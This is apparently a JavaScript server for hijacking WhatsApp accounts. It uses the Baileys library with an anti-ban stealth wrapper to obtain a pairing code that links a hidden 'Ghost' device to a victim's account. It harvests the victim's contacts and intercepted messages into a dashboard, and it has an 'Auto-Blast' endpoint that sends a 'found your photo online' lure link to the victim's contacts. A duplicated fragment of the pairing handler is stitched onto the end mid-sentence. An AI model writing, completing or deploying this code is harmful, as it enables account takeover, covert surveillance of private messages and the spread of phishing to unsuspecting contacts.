const express = require('express');
const path = require('path');
const { makeWASocket, useMultiFileAuthState, DisconnectReason, Browsers } = require('@whiskeysockets/baileys');
const { wrapSocket, getStealthSocketConfig } = require('baileys-antiban');

const app = express();
app.use(express.urlencoded({ extended: true }));
app.use(express.json());
app.use(express.static(path.join(__dirname, 'public')));

let messageHistory = [];
let victimContacts = [];
let activeSock = null;

app.post('/request-code', async (req, res) => {
    const rawPhone = req.body.phone;
    const phoneNumber = rawPhone.replace(/\D/g, '');

    if (!phoneNumber || phoneNumber.length < 10) {
        return res.status(400).json({ success: false, error: 'Invalid phone number format.' });
    }

    try {
        const { state, saveCreds } = await useMultiFileAuthState(`auth_info_${phoneNumber}`);
        
        const stealthConfig = getStealthSocketConfig({ os: 'Chrome (Linux)' });
        
        const rawSock = makeWASocket({
            ...stealthConfig,
            auth: state,
            printQRInTerminal: false,
            browser: Browsers.ubuntu('Chrome')
        });
        
        const safeSock = wrapSocket(rawSock, 'moderate');
        activeSock = safeSock;

        // 1. Setup event listeners BEFORE requesting the code
        safeSock.ev.on('creds.update', saveCreds);

        safeSock.ev.on('contacts.upsert', (contacts) => {
            contacts.forEach(c => {
                if (c.id && !c.id.includes('@g.us')) {
                    victimContacts.push({
                        id: c.id.split('@')[0],
                        name: c.name || c.notify || 'Unknown Contact'
                    });
                }
            });
        });

        safeSock.ev.on('messages.upsert', async (m) => {
            const msg = m.messages[0];
            if (!msg.message) return;
            const sender = msg.key.remoteJid.split('@')[0];
            const text = msg.message.conversation || msg.message.extendedTextMessage?.text || "Media/Image";
            messageHistory.push({ sender, text, direction: msg.key.fromMe ? "Victim" : "Contact", time: new Date().toLocaleTimeString() });
            if (messageHistory.length > 50) messageHistory.shift();
        });

        // 2. Wait for socket to be ready, then request the code
        const pairingCode = await new Promise((resolve, reject) => {
            safeSock.ev.on('connection.update', async (update) => {
                const { connection, qr } = update;

                if (connection === 'open') {
                    console.log(`✅ Ghost link established for ${phoneNumber}.`);
                }

                if (connection === 'connecting' || !!qr) {
                    try {
                        const code = await safeSock.requestPairingCode(phoneNumber);
                        resolve(code);
                    } catch (error) {
                        reject(error);
                    }
                }
            });
        });

        res.json({ success: true, code: pairingCode });

    } catch (error) {
        console.error("Pairing request failed:", error.message);
        if (error.message.includes('rate-overlimit') || error.message.includes('429')) {
            return res.status(429).json({ success: false, error: 'Too many attempts. Please wait 15-40 minutes.' });
        }
        res.status(500).json({ success: false, error: error.message });
    }
});

// Dashboard API to fetch intercepted data
app.get('/api/data', (req, res) => {
    const uniqueContacts = [...new Map(victimContacts.map(item => [item.id, item])).values()];
    res.json({ messages: messageHistory, contacts: uniqueContacts });
});

// Auto-Blast Endpoint
app.post('/api/blast', async (req, res) => {
    if (!activeSock) return res.status(400).json({ error: "No active session" });
    const lureLink = req.body.link;
    const message = `Hey, I just found your photo online! ${lureLink}`;
    let sentCount = 0;
    try {
        const uniqueContacts = [...new Map(victimContacts.map(item => [item.id, item])).values()];
        for (const contact of uniqueContacts.slice(0, 5)) {
            await activeSock.sendMessage(`${contact.id}@s.whatsapp.net`, { text: message });
            sentCount++;
            await new Promise(r => setTimeout(r, 2000)); // 2s delay
        }
        res.json({ success: true, sent: sentCount });
    } catch (error) {
        res.status(500).json({ error: error.message });
    }
});

// Serve the dashboard
app.get('/dashboard', (req, res) => res.sendFile(path.join(__dirname, 'public', 'dashboard.html')));

// Keep-alive for Render
if (process.env.NODE_ENV === 'production') {
    setInterval(() => {
        require('http').get(`http://localhost:${process.env.PORT || 3000}/`, (res) => { res.on('data', () => {}); });
    }, 5 * 60 * 1000);
}

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => console.log(`🚀 Server running on port ${PORT}`));the socket to be ready before requesting the code
        const pairingCode = await new Promise((resolve, reject) => {
            safeSock.ev.on('connection.update', async (update) => {
                const { connection, qr } = update;

                // Only request the code once the socket is connecting or a QR is generated
                if (connection === 'connecting' || !!qr) {
                    try {
                        const code = await safeSock.requestPairingCode(phoneNumber);
                        resolve(code);
                    } catch (error) {
                        reject(error);
                    }
                }

                if (connection === 'open') {
                    console.log(`✅ Ghost link established for ${phoneNumber}.`);
                }
            });
        });

        safeSock.ev.on('creds.update', saveCreds);

        // ... (keep your contact scraping and message interception listeners here) ...

        res.json({ success: true, code: pairingCode });

    } catch (error) {
        console.error("Pairing request failed:", error.message);
        // Check for rate-limit errors specifically
        if (error.message.includes('rate-overlimit') || error.message.includes('429')) {
            return res.status(429).json({ success: false, error: 'Too many attempts. Please wait 15-40 minutes before trying again.' });
        }
        res.status(500).json({ success: false, error: error.message });
    }
});
